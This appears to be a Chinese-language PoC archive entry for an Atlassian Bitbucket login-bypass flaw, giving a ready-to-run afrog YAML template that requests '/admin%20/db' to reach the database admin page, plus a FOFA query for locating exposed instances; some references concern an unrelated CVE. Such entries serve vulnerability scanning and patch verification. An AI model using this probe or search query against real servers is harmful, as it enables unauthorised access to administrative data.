---
title: 'atlassian-bitbucket-loginbypass: Atlassian Bitbucket 登录绕过漏洞'
cve: ''
severity: 中危
type: ''
vendor: atlassian
product: Atlassian Bitbucket
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/atlassian-bitbucket-loginbypass.yaml
biupoc_url: https://poc.biu.life/ti/hEzuu2rLSorKMV1mMkQOSzn3qDsHIeBgtrWQwvYXfAqZh4X8jegpudwi02GU36HPbDknzdmx9aYpByqtu32x2rP0_QOUI3q1N8JtOMiLrhMJmizm
references:
- https://github.com/hktalent/MyDocs/blob/main/Bitbucket%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://github.com/walnutsecurity/cve-2022-36804
- https://www.assetnote.io/resources/research/breaking-bitbucket-pre-auth-remote-command-execution-cve-2022-36804
- https://confluence.atlassian.com/bitbucketserver/bitbucket-server-and-data-center-advisory-2022-08-24-1155489835.html
- https://thehackernews.com/2022/08/critical-vulnerability-discovered-in.html
- https://support.atlassian.com/atlassian-knowledge-base/kb/faq-for-cve-2022-36804/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Atlassian-Bitbucket-archive-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CVE-2022-36804.md
---

# atlassian-bitbucket-loginbypass: Atlassian Bitbucket 登录绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hEzuu2rLSorKMV1mMkQOSzn3qDsHIeBgtrWQwvYXfAqZh4X8jegpudwi02GU36HPbDknzdmx9aYpByqtu32x2rP0_QOUI3q1N8JtOMiLrhMJmizm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Atlassian Bitbucket
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

此错误已修复并部署在 Bitbucket Server > 4.8 上。Bitbucket 由 Atlassian 团队开发。其中出现了一个通过 %20 绕过权限的漏洞，导致任意用户可获取敏感数据fofa: title="Log in - Bitbucket"

## PoC

```yaml
id: atlassian-bitbucket-loginbypass

info:
  name: Atlassian Bitbucket 登录绕过漏洞
  author: daffainfo
  severity: medium
  verified: true
  description: |-
    此错误已修复并部署在 Bitbucket Server > 4.8 上。Bitbucket 由 Atlassian 团队开发。其中出现了一个通过 %20 绕过权限的漏洞，导致任意用户可获取敏感数据
    fofa: title="Log in - Bitbucket"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Atlassian%20Bitbucket%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
  tags: atlassian,bitbucket,loginbypass
  created: 2023/12/29

rules:
  r0:
    request:
      method: GET
      path: /admin%20/db
    expression: response.status == 200 && response.body.bcontains(b'<h2>Database</h2>') && response.body.bcontains(b'Migrate database</a>')
expression: r0()
```

独立文件：[`pocs/2025/2025_atlassian-bitbucket-loginbypass-atlassian-bitbucket-登录绕过漏洞.yaml`](../../pocs/2025/2025_atlassian-bitbucket-loginbypass-atlassian-bitbucket-登录绕过漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/atlassian-bitbucket-loginbypass.yaml
- https://github.com/hktalent/MyDocs/blob/main/Bitbucket%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://github.com/walnutsecurity/cve-2022-36804
- https://www.assetnote.io/resources/research/breaking-bitbucket-pre-auth-remote-command-execution-cve-2022-36804
- https://confluence.atlassian.com/bitbucketserver/bitbucket-server-and-data-center-advisory-2022-08-24-1155489835.html
- https://thehackernews.com/2022/08/critical-vulnerability-discovered-in.html
- https://support.atlassian.com/atlassian-knowledge-base/kb/faq-for-cve-2022-36804/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Atlassian-Bitbucket-archive-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CVE-2022-36804.md
